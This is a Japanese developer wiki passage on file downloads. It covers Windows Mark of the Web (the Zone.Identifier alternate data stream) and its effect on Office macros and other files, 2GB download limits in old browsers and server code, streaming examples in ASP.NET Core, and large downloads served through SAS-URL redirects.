- streamsコマンドでNTFSの代替データ・ストリーム情報を表示／削除する － ＠IT\
  https://atmarkit.itmedia.co.jp/fwin2k/win2ktips/1363streams/streams.html

> **補足（ZoneId は現在「MOTW」と呼ばれ、重要性が増した）**: 原文が\
> 記録している仕組みは、現在\
> **MOTW（Mark of the Web）** という名で呼ばれ、\
> **むしろ役割が拡大している**。
>
> ```
> 【実体】
>    NTFS の【代替データ ストリーム（ADS）】に記録される
>      ファイル名:Zone.Identifier
>
>    [ZoneTransfer]
>    ZoneId=3                     ← 3 = インターネット
>    ReferrerUrl=https://...
>    HostUrl=https://.../file.xlsx
>
>    ZoneId: 0=ローカル 1=イントラネット 2=信頼済み
>            3=インターネット 4=制限付き
> ```
>
> **現在 MOTW が効く場面（大幅に増えた）**:
>
> | 対象 | 挙動 |
> | --- | --- |
> | **Office ファイル** | **保護ビューで開く**（マクロ実行不可）★ |
> | **マクロ付き Office**（.xlsm 等） | **2022 年以降、既定でマクロがブロックされる** ★ |
> | 実行ファイル | SmartScreen の警告 |
> | **.NET / MSBuild** | ビルドで警告（[MSBuild：Mark of the Web](MS_MSBuildMarkOfTheWeb)） |
> | スクリプト（.ps1 等） | 実行ポリシーで制限 |
> | ZIP の中身 | **展開時に MOTW が伝播する**（Windows 11） |
>
> ```
> 【業務システムへの影響】★ 実際に問い合わせが来る
>    「Web システムから DL した Excel でマクロが動かない」
>      → MOTW が付いているため（正常な動作）
>
>    【正しい対処】
>       ・利用者に「編集を有効にする」を案内する
>       ・または【信頼できる場所】に配置する運用にする
>       ・または【デジタル署名されたマクロ】にする
>       ・グループ ポリシーで信頼済みサイトに登録する
>
>    【やってはいけない対処】
>       ・MOTW を一律で無効化する（防御を捨てることになる）★
> ```
>
> ```powershell
> # MOTW の確認・削除（PowerShell では Sysinternals 不要）
> Get-Content .\file.xlsx -Stream Zone.Identifier
> Unblock-File .\file.xlsx
> ```
>
> **サーバ側で MOTW を制御することはできない**\
> （クライアント側でファイルを保存する際に付与されるため）。\
> **「ダウンロードしたファイルには MOTW が付く」ことを前提に\
> 運用を設計する**必要がある。

### 2GB制限

- 2GB 以上のファイルを扱えないケースがあるので注意する。

- ダウンロードというより[ファイルシステム](MS_FileSystem)＆ API の使い方に起因する話。
  - [2GB、4GB制限](MS_FileSystem)

#### IE

- [XP] 2GB 以上のファイルのダウンロードに失敗します\
  https://answers.microsoft.com/ja-jp/ie/forum/ie8-windows_other/xp-2gb/b9cf38e4-3780-48fa-85a2-8c20c397f35e
  - Internet Explorer 6: 2GB
  - Internet Explorer 7: 4GB
  - Internet Explorer 8: 上限なし

  - You cannot download files that are 2 GB or larger\
    https://support.microsoft.com/kb/298618/en-us

> **補足（現在の 2GB 問題）**: ブラウザ側の制限は解消したが、\
> **サーバ側の実装で今も当たる**\
> （[アップロードのいろいろ](MS_UploadTopics) と同じ構図）。
>
> ```
> 【今も 2GB で壊れる実装】
>    ・byte[] に全部読んでから返す（配列の上限）
>    ・MemoryStream に溜める（内部が byte[]）★
>    ・Response.BinaryWrite(全体) を一度に呼ぶ
>
> 【壊れない実装】
>    ・FileStream / ストリームのまま流す
>    ・PhysicalFile / File(stream) を使う
>    ・そもそも【オブジェクト ストレージから直接ダウンロードさせる】★
> ```
>
> ```csharp
> // ✗ 2GB で落ちる
> var bytes = System.IO.File.ReadAllBytes(path);
> return File(bytes, "application/zip", "big.zip");
>
> // ○ ストリーム（メモリ使用量が一定）
> return PhysicalFile(path, "application/zip", "big.zip",
>                     enableRangeProcessing: true);
> ```
>
> **大容量ダウンロードの現在の定石**:
>
> ```
> 【SAS URL / 署名付き URL によるリダイレクト】
>
>   ① ブラウザ → アプリ： GET /api/files/123/download
>   ② アプリ： 【認可を確認】し、期限付きの読み取り URL を発行
>   ③ アプリ → ブラウザ： 302 Redirect（SAS URL へ）
>   ④ ブラウザ → Blob Storage： 直接ダウンロード
>
>  → アプリの帯域・メモリ・タイムアウトを消費しない ★
>  → Range / レジューム / CDN もストレージ側が担う
>  → 【認可はアプリが握ったまま】である点が重要
> ```

## 参考

### [アップロードのいろいろ](MS_UploadTopics)

### Open 棟梁 Wiki

- [ファイルのダウンロード](OTR_FileDownload)

### Microsoft Learn

- ASP.NET Core でのファイルのダウンロード（FileResult）\
  https://learn.microsoft.com/ja-jp/aspnet/core/mvc/controllers/actions
- ASP.NET Core での静的ファイル\
  https://learn.microsoft.com/ja-jp/aspnet/core/fundamentals/static-files
- Mark of the Web と Office のマクロ ブロック\
  https://learn.microsoft.com/ja-jp/deployoffice/security/internet-macros-blocked
- 共有アクセス署名 (SAS) の概要\
  https://learn.microsoft.com/ja-jp/azure/storage/common/storage-sas-overview

---

Tags: 移行, その他、開発の色々
